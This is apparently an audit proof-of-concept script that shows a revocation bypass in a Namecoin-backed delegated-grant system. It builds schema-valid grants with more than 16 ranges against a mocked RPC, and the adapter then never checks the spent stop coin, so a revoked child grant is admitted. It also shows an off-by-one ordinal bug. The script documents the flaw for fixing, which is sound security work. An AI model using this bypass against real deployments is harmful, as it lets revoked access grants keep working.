#!/usr/bin/env python3
"""PoC for HIGH-01: Delegated Grant Stop-Coin Revocation Bypass & 0-Based Ordinal Bug in tools/nc_rpc_adapter.py.

Proves three compounded defects in tools/nc_rpc_adapter.py:
  1. `_collect_wire_hints` (L284-295) reads `delegate.ranges` instead of the
     schema-defined `delegate.groups[*].ranges` (`schemas/grant.schema.json`).
     For EVERY schema-valid delegated grant with `range.count > 16` (valid up to 2048),
     `delegate_ranges_by_grant` is empty and `standalone_ranges` skips `count > 16` (L425).
  2. `_expand_delegate_range_outpoints` (L399-417) uses 0-based ordinals instead of
     SPEC-06 §3 1-based ordinals (`seallink_verifier.py:11373`), shifting every row/stop
     coin vout by +1 and silently dropping the final ordinal (`ordinal == count`).
  3. End-to-end revocation bypass: when a delegator funds row coins and stop coins in
     a single funding transaction (or any tx already present in ChainView.txs) with
     `count = 20` and revokes child `ordinal = 1` by spending its stop coin on chain,
     `ColdNamecoinObserver.build_chain_view()` NEVER checks `gettxout` or `_find_spender_cold`
     on the stop coin, emits it as UNSPENT in ChainView, and `Tier1Verifier.verify_invocation()`
     SILENTLY ADMITS the revoked/stopped child grant instead of refusing `GRANT_ROW_STOPPED`!
  4. Also proves `nc_rpc_adapter.py` Test 23 (L2867) masked both bugs with a schema-invalid grant.
"""
from __future__ import annotations

import copy
import hashlib
import json
import sys
from pathlib import Path
from typing import Any

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import nc_rpc_adapter as nca  # noqa: E402
import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402


def _det_bip340_key(seed: bytes) -> tuple[bytes, str]:
    d = hashlib.sha256(seed).digest()
    return d, sl.xonly_pubkey(d)


def _det_comp_key(seed: bytes) -> tuple[bytes, str]:
    d = hashlib.sha256(seed).digest()
    return d, sl.compressed_pubkey(d)


def _sign_bip340(payload: dict[str, Any], priv: bytes, pub_x: str) -> dict[str, Any]:
    return sl.sign_envelope(payload, [priv], policy_pks=[pub_x], m=1, alg="bip340")


def _mk_p2wpkh_wit(priv: bytes, pub_hex: str) -> list[str]:
    # Minimal canonical DER + SIGHASH_ALL (0x01) + compressed pubkey for Witness Profile W
    dummy_der_sig = "30440220" + "11" * 32 + "0220" + "22" * 32 + "01"
    return [dummy_der_sig, pub_hex]


def main() -> None:
    net = "main"
    gen = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"

    # ------------------------------------------------------------------
    # PART A: Demonstrate Test 23's fixture is schema-invalid & 0-based bug
    # ------------------------------------------------------------------
    t23_fake_grant = {
        "type": "seallink-grant/1",
        "delegate": {
            "ranges": [
                {"txid": "aa" * 32, "first": 0, "count": 2048, "stop_txid": "bb" * 32, "stop_first": 0}
            ]
        },
    }
    schema_err_t23 = sv.validate_against_schema("schemas/grant.schema.json", {"payload": t23_fake_grant, "signatures": {"policy": {"m": 1, "pks": ["11" * 32]}, "sigs": [{"pk": "11" * 32, "sig": "22" * 64}]}}, require_jsonschema=True)
    assert schema_err_t23 is not None, "Expected Test 23 grant to fail schemas/grant.schema.json"
    print(f"[Part A] nc_rpc_adapter.py Test 23 fixture vs schemas/grant.schema.json -> INVALID ({schema_err_t23[:72]}...)")

    # Show 0-based bug directly on _expand_delegate_range_outpoints:
    # Under SPEC-06 §3 (1-based ordinal): ordinal=1 -> vout=first+0, ordinal=20 -> vout=first+19.
    out_bug: set[tuple[str, int]] = set()
    tx_bug: set[str] = set()
    nca._expand_delegate_range_outpoints(
        delegate_ranges_by_grant={"11" * 32: [{"txid": "aa" * 32, "first": 10, "count": 20, "stop_txid": "bb" * 32, "stop_first": 50}]},
        used_parent_ordinals={"11" * 32: {1, 20}},
        standalone_ranges=[],
        outpoints=out_bug,
        txids=tx_bug,
    )
    print(f"[Part A] _expand_delegate_range_outpoints for 1-based ordinals {{1, 20}} (first=10, stop_first=50, count=20):")
    print(f"         Expected (SPEC-06 §3 1-based): (aa.., 10), (bb.., 50), (aa.., 29), (bb.., 69)")
    print(f"         Actual   (nc_rpc_adapter)    : {sorted(out_bug)}")
    assert ("aa" * 32, 10) not in out_bug and ("bb" * 32, 50) not in out_bug, "ordinal=1 missed vout first+0!"
    assert ("aa" * 32, 11) in out_bug and ("bb" * 32, 51) in out_bug, "ordinal=1 shifted to first+1!"
    assert ("aa" * 32, 29) not in out_bug and ("bb" * 32, 69) not in out_bug, "ordinal=20 silently dropped!"

    # ------------------------------------------------------------------
    # PART B: Full end-to-end ColdNamecoinObserver -> Tier1Verifier stop-coin bypass!
    # ------------------------------------------------------------------
    d_owner, pk_owner = _det_comp_key(b"poc04-owner")
    d_grant, pk_grant = _det_bip340_key(b"poc04-grant-role")
    d_del, pk_del = _det_bip340_key(b"poc04-delegate")
    d_exec, pk_exec = _det_bip340_key(b"poc04-exec")
    d_rcpt, pk_rcpt = _det_bip340_key(b"poc04-rcpt")
    d_notary_owner, pk_notary_owner = _det_comp_key(b"poc04-notary-owner")
    d_notary_role, pk_notary_role = _det_bip340_key(b"poc04-notary-role")

    d_parent_seal, pk_parent_seal = _det_comp_key(b"poc04-parent-seal")
    d_child_seal, pk_child_seal = _det_comp_key(b"poc04-child-seal")
    d_row, pk_row = _det_comp_key(b"poc04-row")
    d_stop, pk_stop = _det_comp_key(b"poc04-stop")
    d_fund, pk_fund = _det_comp_key(b"poc04-fund")

    owner_pol = {"kind": "key", "pk": pk_owner}
    parent_seal_pol = {"kind": "key", "pk": pk_parent_seal}
    child_seal_pol = {"kind": "key", "pk": pk_child_seal}
    row_pol = {"kind": "key", "pk": pk_row}
    stop_pol = {"kind": "key", "pk": pk_stop}
    fund_pol = {"kind": "key", "pk": pk_fund}
    notary_owner_pol = {"kind": "key", "pk": pk_notary_owner}

    owner_spk = sl.compile_script_policy(owner_pol)[0].hex()
    parent_seal_spk = sl.compile_script_policy(parent_seal_pol)[0].hex()
    child_seal_spk = sl.compile_script_policy(child_seal_pol)[0].hex()
    row_spk = sl.compile_script_policy(row_pol)[0].hex()
    stop_spk = sl.compile_script_policy(stop_pol)[0].hex()
    fund_spk = sl.compile_script_policy(fund_pol)[0].hex()
    notary_owner_spk = sl.compile_script_policy(notary_owner_pol)[0].hex()

    # Chain blocks 0 and 99..112 (tip=112)
    block_hashes = {0: gen, **{h: hashlib.sha256(f"blk-{h}".encode()).hexdigest() for h in range(99, 113)}}
    now_ts = 1795220500

    # Issuer name registration (h=100) + funding tx (h=100) containing:
    #   vout 0..19  : 20 row coins (count=20 > 16!)
    #   vout 20..39 : 20 stop coins (stop_first=20, count=20 > 16!)
    #   vout 40     : parent grant seal
    #   vout 41     : parent linkage outpoint (vout 40 + 1)
    #   vout 42     : child grant seal
    #   vout 43     : child linkage outpoint (vout 42 + 1)
    #   vout 44..46 : general funding coins
    txid_name_new = hashlib.sha256(b"tx-name-new").hexdigest()
    txid_name_fu = hashlib.sha256(b"tx-name-fu").hexdigest()
    txid_notary_new = hashlib.sha256(b"tx-notary-new").hexdigest()
    txid_notary_fu = hashlib.sha256(b"tx-notary-fu").hexdigest()
    txid_root_coin = hashlib.sha256(b"tx-root-coin").hexdigest()
    txid_pool_fund = hashlib.sha256(b"tx-pool-fund").hexdigest()

    name_val = json.dumps({"v": 1, "link": {"grant": pk_grant}}, separators=(",", ":"), sort_keys=True)
    name_fu_spk = sl.encode_name_output("NAME_FIRSTUPDATE", bytes.fromhex(owner_spk), name=b"id/alice", rand=b"\x01" * 20, value=name_val.encode()).hex()
    name_new_spk = sl.encode_name_output("NAME_NEW", bytes.fromhex(owner_spk), hash20=sl.hash160(b"\x01" * 20 + b"id/alice")).hex()

    notary_val = json.dumps({"v": 1, "link": {"notary": pk_notary_role}}, separators=(",", ":"), sort_keys=True)
    notary_fu_spk = sl.encode_name_output("NAME_FIRSTUPDATE", bytes.fromhex(notary_owner_spk), name=b"id/notary", rand=b"\x02" * 20, value=notary_val.encode()).hex()
    notary_new_spk = sl.encode_name_output("NAME_NEW", bytes.fromhex(notary_owner_spk), hash20=sl.hash160(b"\x02" * 20 + b"id/notary")).hex()

    pool_vouts: list[dict[str, Any]] = []
    for i in range(20):
        pool_vouts.append({"n": i, "value": 0.0001, "scriptPubKey": {"hex": row_spk}})
    for i in range(20, 40):
        pool_vouts.append({"n": i, "value": 0.0001, "scriptPubKey": {"hex": stop_spk}})
    pool_vouts.extend([
        {"n": 40, "value": 0.0001, "scriptPubKey": {"hex": parent_seal_spk}},
        {"n": 41, "value": 0.0001, "scriptPubKey": {"hex": fund_spk}},
        {"n": 42, "value": 0.0001, "scriptPubKey": {"hex": child_seal_spk}},
        {"n": 43, "value": 0.0001, "scriptPubKey": {"hex": fund_spk}},
        {"n": 44, "value": 0.0001, "scriptPubKey": {"hex": fund_spk}},
    ])

    # Build 100% Draft 2020-12 schema-valid parent grant (count = 20, optional_stop)
    parent_payload: dict[str, Any] = {
        "type": "seallink-grant/1",
        "network": net,
        "genesis": gen,
        "issuer": {
            "name": "id/alice",
            "registration": {"txid": txid_name_fu, "vout": 0},
            "owner_policy": owner_pol,
            "role_policy": {"m": 1, "pks": [pk_grant]},
        },
        "recipient": {"mode": "key", "key": pk_rcpt},
        "executor": {"name": "id/alice", "key": pk_exec},
        "capabilities": [
            {
                "action": "mail/read",
                "target": "mailbox:id/alice:work",
                "where": {"folder": {"in": ["Invoices"]}},
                "quotas": [{"kind": "seallink/count", "resource": "mailbox:id/alice:work", "unit": "messages", "max": "100", "window": "term"}],
            }
        ],
        "recent_block": block_hashes[100],
        "not_before_height": 100,
        "not_after_height": 200,
        "min_depth": 1,
        "revocation": {
            "mode": "seal",
            "construction": "W",
            "kind": "revocable",
            "seal": {"txid": txid_pool_fund, "vout": 40, "script_policy": parent_seal_pol},
        },
        "delegate": {
            "key": pk_del,
            "child_seal_key": pk_child_seal,
            "pools": [{"kind": "seallink/count", "resource": "mailbox:id/alice:work", "unit": "messages", "max": "100", "window": "term"}],
            "groups": [
                {
                    "ranges": [
                        {
                            "txid": txid_pool_fund,
                            "first": 0,
                            "count": 20,  # Schema-valid (1..2048), > 16!
                            "script_policy": row_pol,
                            "stop_txid": txid_pool_fund,
                            "stop_first": 20,
                            "stop_script_policy": stop_pol,
                        }
                    ],
                    "template": {
                        "executor": {"name": "id/alice", "key": pk_exec},
                        "recipient_rule": {"mode": "exact_key", "key": pk_rcpt},
                        "notary_mode": "optional_stop",
                        "notary_name": "id/notary",
                        "capabilities": [
                            {
                                "action": "mail/read",
                                "target": "mailbox:id/alice:work",
                                "where": {"folder": {"in": ["Invoices"]}},
                                "quotas": [{"kind": "seallink/count", "resource": "mailbox:id/alice:work", "unit": "messages", "max": "5", "window": "term"}],
                            }
                        ],
                    },
                }
            ],
            "notaries": [
                {"name": "id/notary", "registration": {"txid": txid_notary_fu, "vout": 0}, "owner_policy": notary_owner_pol}
            ],
        },
    }
    parent_env = _sign_bip340(parent_payload, d_grant, pk_grant)
    assert sv.validate_against_schema("schemas/grant.schema.json", parent_env, require_jsonschema=True) is None
    parent_gid = sl.object_id(parent_payload)
    parent_ca = sl.content_addr(parent_env)

    # Build 100% schema-valid child grant at 1-based ordinal=1 (row coin=(txid_pool_fund, 0), stop coin=(txid_pool_fund, 20))
    child_payload: dict[str, Any] = {
        "type": "seallink-grant/1",
        "network": net,
        "genesis": gen,
        "parent": {"grant_id": parent_gid, "ordinal": 1},
        "recipient": {"mode": "key", "key": pk_rcpt},
        "executor": {"name": "id/alice", "key": pk_exec},
        "capabilities": [
            {
                "action": "mail/read",
                "target": "mailbox:id/alice:work",
                "where": {"folder": {"in": ["Invoices"]}},
                "quotas": [{"kind": "seallink/count", "resource": "mailbox:id/alice:work", "unit": "messages", "max": "5", "window": "term"}],
            }
        ],
        "recent_block": block_hashes[102],
        "not_before_height": 102,
        "not_after_height": 190,
        "min_depth": 1,
        "revocation": {
            "mode": "seal",
            "construction": "W",
            "kind": "revocable",
            "seal": {"txid": txid_pool_fund, "vout": 42, "script_policy": child_seal_pol},
        },
    }
    child_env = _sign_bip340(child_payload, d_del, pk_del)
    assert sv.validate_against_schema("schemas/grant.schema.json", child_env, require_jsonschema=True) is None
    child_gid = sl.object_id(child_payload)
    child_ca = sl.content_addr(child_env)

    # Anchor parent grant at h=102 (spending linkage vout 41)
    parent_iss_digest = sl.signing_digest(
        {"genesis": gen, "grant_content_addr": parent_ca, "grant_id": parent_gid, "type": "seallink-issuance/1"}
    ).hex()
    child_iss_digest = sl.signing_digest(
        {"genesis": gen, "grant_content_addr": child_ca, "grant_id": child_gid, "type": "seallink-issuance/1"}
    ).hex()
    txid_parent_anchor = hashlib.sha256(b"tx-parent-anchor").hexdigest()
    tx_parent_anchor = {
        "txid": txid_parent_anchor,
        "version": 2,
        "blockhash": block_hashes[102],
        "confirmations": 11,
        "vin": [{"txid": txid_pool_fund, "vout": 41, "scriptSig": {"hex": ""}, "txinwitness": _mk_p2wpkh_wit(d_fund, pk_fund), "sequence": 0xFFFFFFFE}],
        "vout": [{"n": 0, "value": 0.0, "scriptPubKey": {"hex": sl.encode_opreturn(0x01, parent_iss_digest).hex()}}],
    }

    # Anchor child grant at h=104 (spending row coin (txid_pool_fund, 0) + linkage vout 43)
    txid_child_anchor = hashlib.sha256(b"tx-child-anchor").hexdigest()
    tx_child_anchor = {
        "txid": txid_child_anchor,
        "version": 2,
        "blockhash": block_hashes[104],
        "confirmations": 9,
        "vin": [
            {"txid": txid_pool_fund, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": _mk_p2wpkh_wit(d_row, pk_row), "sequence": 0xFFFFFFFE},
            {"txid": txid_pool_fund, "vout": 43, "scriptSig": {"hex": ""}, "txinwitness": _mk_p2wpkh_wit(d_fund, pk_fund), "sequence": 0xFFFFFFFE},
        ],
        "vout": [{"n": 0, "value": 0.0, "scriptPubKey": {"hex": sl.encode_opreturn(0x01, child_iss_digest).hex()}}],
    }

    # *** ON-CHAIN REVOCATION: Notary SPENDS STOP COIN (txid_pool_fund, 20) at h=108 (CONFIRMED 5 blocks deep!) ***
    txid_stop_spend = hashlib.sha256(b"tx-stop-spend").hexdigest()
    tx_stop_spend = {
        "txid": txid_stop_spend,
        "version": 2,
        "blockhash": block_hashes[108],
        "confirmations": 5,
        "vin": [{"txid": txid_pool_fund, "vout": 20, "scriptSig": {"hex": ""}, "txinwitness": _mk_p2wpkh_wit(d_stop, pk_stop), "sequence": 0xFFFFFFFE}],
        "vout": [{"n": 0, "value": 0.00009, "scriptPubKey": {"hex": stop_spk}}],
    }

    # Build invocation using the STOPPED/REVOKED child grant!
    inv_payload: dict[str, Any] = {
        "type": "seallink-invocation/1",
        "network": net,
        "genesis": gen,
        "proof_path": [
            {"grant_id": parent_gid, "issuance_txid": txid_parent_anchor},
            {"grant_id": child_gid, "issuance_txid": txid_child_anchor},
        ],
        "executor": {"name": "id/alice", "key": pk_exec},
        "action": "mail/read",
        "target": "mailbox:id/alice:work",
        "arguments": {"folder": "Invoices", "message_id": "msg-001", "max_bytes": "1024"},
        "nonce": "cc" * 32,
        "iat": now_ts - 10,
        "exp": now_ts + 60,
    }
    inv_env = _sign_bip340(inv_payload, d_rcpt, pk_rcpt)
    assert sv.validate_against_schema("schemas/invocation.schema.json#/$defs/Invocation", inv_env, require_jsonschema=True) is None

    # Mock Namecoin RPC backing ColdNamecoinObserver
    txs_rpc: dict[str, dict[str, Any]] = {
        txid_name_new: {
            "txid": txid_name_new, "version": 0x7100, "blockhash": block_hashes[100], "confirmations": 13,
            "vin": [], "vout": [{"n": 0, "value": 0.01, "scriptPubKey": {"hex": name_new_spk}}],
        },
        txid_name_fu: {
            "txid": txid_name_fu, "version": 0x7100, "blockhash": block_hashes[100], "confirmations": 13,
            "vin": [{"txid": txid_name_new, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": _mk_p2wpkh_wit(d_owner, pk_owner)}],
            "vout": [{"n": 0, "value": 0.01, "scriptPubKey": {"hex": name_fu_spk}}],
        },
        txid_notary_new: {
            "txid": txid_notary_new, "version": 0x7100, "blockhash": block_hashes[100], "confirmations": 13,
            "vin": [], "vout": [{"n": 0, "value": 0.01, "scriptPubKey": {"hex": notary_new_spk}}],
        },
        txid_notary_fu: {
            "txid": txid_notary_fu, "version": 0x7100, "blockhash": block_hashes[100], "confirmations": 13,
            "vin": [{"txid": txid_notary_new, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": _mk_p2wpkh_wit(d_notary_owner, pk_notary_owner)}],
            "vout": [{"n": 0, "value": 0.01, "scriptPubKey": {"hex": notary_fu_spk}}],
        },
        txid_root_coin: {
            "txid": txid_root_coin, "version": 2, "blockhash": block_hashes[99], "confirmations": 14,
            "vin": [], "vout": [{"n": 0, "value": 1.0, "scriptPubKey": {"hex": fund_spk}}],
        },
        txid_pool_fund: {
            "txid": txid_pool_fund, "version": 2, "blockhash": block_hashes[100], "confirmations": 13,
            "vin": [{"txid": txid_root_coin, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": _mk_p2wpkh_wit(d_fund, pk_fund), "sequence": 0xFFFFFFFE}],
            "vout": pool_vouts,
        },
        txid_parent_anchor: tx_parent_anchor,
        txid_child_anchor: tx_child_anchor,
        txid_stop_spend: tx_stop_spend,
    }
    # Spent UTXO set: (txid_pool_fund, 0), (txid_pool_fund, 20) [STOP COIN SPENT!], 41, 43
    spent_utxos = {(txid_pool_fund, 0), (txid_pool_fund, 20), (txid_pool_fund, 41), (txid_pool_fund, 43)}
    blocks_rpc = {}
    for h, bh in block_hashes.items():
        b_txs = [tx for tx in txs_rpc.values() if tx.get("blockhash") == bh]
        blocks_rpc[bh] = {
            "hash": bh, "height": h, "time": now_ts - (112 - h) * 600,
            "mediantime": now_ts - (112 - h) * 600, "confirmations": 113 - h,
            "tx": b_txs,
        }
    gettxout_calls: list[tuple[str, int]] = []

    def mock_rpc(method: str, *args: Any) -> Any:
        if method == "getblockchaininfo":
            return {"chain": "main", "blocks": 112, "headers": 112, "bestblockhash": block_hashes[112], "initialblockdownload": False, "mediantime": now_ts}
        if method == "getindexinfo":
            return {"txindex": {"synced": True, "best_block_height": 112}}
        if method == "getblockhash":
            return block_hashes[int(args[0])]
        if method == "getblockheader":
            bh = str(args[0])
            b = blocks_rpc[bh]
            return {"hash": bh, "height": b["height"], "time": b["time"], "mediantime": b["mediantime"], "confirmations": b["confirmations"]}
        if method == "getblock":
            return blocks_rpc[str(args[0])]
        if method == "getrawmempool":
            return []
        if method == "getrawtransaction":
            txd = txs_rpc.get(str(args[0]))
            if txd is None:
                raise RuntimeError("error code: -5 No such mempool or blockchain transaction")
            return txd
        if method == "gettxout":
            key = (str(args[0]), int(args[1]))
            gettxout_calls.append(key)
            if key in spent_utxos:
                return None  # SPENT ON CHAIN!
            txd_u = txs_rpc[key[0]]
            out_u = next(o for o in txd_u["vout"] if int(o["n"]) == key[1])
            return {"bestblock": block_hashes[112], "confirmations": 13, "value": out_u["value"], "scriptPubKey": out_u["scriptPubKey"]}
        if method == "name_history":
            nm = str(args[0])
            if nm == "id/alice":
                return [{"name": "id/alice", "txid": txid_name_fu, "vout": 0, "height": 100, "expired": False, "expires_in": 35988}]
            if nm == "id/notary":
                return [{"name": "id/notary", "txid": txid_notary_fu, "vout": 0, "height": 100, "expired": False, "expires_in": 35988}]
            return []
        raise RuntimeError(f"Unexpected RPC {method} {args}")

    def mock_peer(method: str, *args: Any) -> Any:
        if method == "getblockchaininfo":
            return {"chain": "main", "blocks": 112, "headers": 112, "bestblockhash": block_hashes[112], "initialblockdownload": False}
        if method == "getblockhash":
            return block_hashes[int(args[0])]
        raise RuntimeError(f"Unexpected peer RPC {method}")

    observer = nca.ColdNamecoinObserver(
        mock_rpc,
        [("peer-1", mock_peer)],
        network=net,
        clock_mode="operational",
        clock_now_fn=lambda: now_ts,
    )

    wire_objects = [inv_env, parent_env, child_env]
    cv_raw = observer.build_chain_view(wire_objects=wire_objects)
    cv = sv.ChainView(cv_raw)

    stop_out_view = cv_raw["txs"][txid_pool_fund]["outputs"]["20"]
    print()
    print(f"[Part B] Stop coin (txid_pool_fund, vout=20) is CONFIRMED SPENT on-chain by {txid_stop_spend[:16]}... at h=108.")
    print(f"         Did ColdNamecoinObserver call gettxout on stop coin (vout=20)? {(txid_pool_fund, 20) in gettxout_calls}")
    print(f"         ChainView output['20'] emitted by ColdNamecoinObserver: {stop_out_view}")
    assert (txid_pool_fund, 20) not in gettxout_calls
    assert "spent_by_txid" not in stop_out_view and not stop_out_view.get("absent_from_utxo")

    # Run Tier1Verifier.verify_invocation() using the ChainView built by ColdNamecoinObserver!
    verifier = sv.Tier1Verifier(pinned_network=net, pinned_genesis=gen, require_jsonschema=True)
    journal = sv.FencedJournal("ee" * 32, chain_scope=(net, gen))
    exec_cfg = {
        "name": "id/alice",
        "key": pk_exec,
        "service_type": "mail",
        "actions": ["mail/read"],
        "self_hosted": True,
        "pin": {"name": "id/alice", "registration": {"txid": txid_name_fu, "vout": 0}, "owner_policy": owner_pol},
    }
    bundle = {"grants": [parent_env, child_env]}
    res = verifier.verify_invocation(
        inv_env,
        bundle,
        cv,
        journal,
        exec_cfg,
        actual_message_meta={"folder": "Invoices", "message_id": "msg-001", "size_bytes": 69},
    )
    print(f"         Tier1Verifier.verify_invocation() verdict on REVOKED/STOPPED child grant: {res.verdict} (refusal={res.refusal_code})")
    assert res.verdict == "ADMIT", f"Expected bypass ADMIT, got {res}"

    # Contrast: when stop coin spend IS properly reflected in ChainView, Tier1Verifier refuses GRANT_ROW_STOPPED!
    cv_fixed_raw = copy.deepcopy(cv_raw)
    cv_fixed_raw["txs"][txid_pool_fund]["outputs"]["20"]["spent_by_txid"] = txid_stop_spend
    cv_fixed_raw["txs"][txid_stop_spend] = {
        "confirmed_height": 108, "block_hash": block_hashes[108], "version": 2,
        "inputs": [{"prev_txid": txid_pool_fund, "prev_vout": 20}],
        "outputs": {"0": {"script_pubkey_hex": stop_spk, "value_sat": 9000}},
    }
    journal2 = sv.FencedJournal("ff" * 32, chain_scope=(net, gen))
    res_fixed = verifier.verify_invocation(
        inv_env,
        bundle,
        sv.ChainView(cv_fixed_raw),
        journal2,
        exec_cfg,
        actual_message_meta={"folder": "Invoices", "message_id": "msg-001", "size_bytes": 69},
    )
    print(f"         With stop coin spend observed, Tier1Verifier correctly returns: {res_fixed.verdict} ({res_fixed.refusal_code})")
    assert res_fixed.verdict == "REFUSE" and res_fixed.refusal_code == "GRANT_ROW_STOPPED"
    print()
    print("CONFIRMED HIGH-01: ColdNamecoinObserver completely bypasses stop-coin revocation on")
    print("schema-valid delegated grants (count > 16) and has a 0-based ordinal off-by-one bug.")


if __name__ == "__main__":
    main()
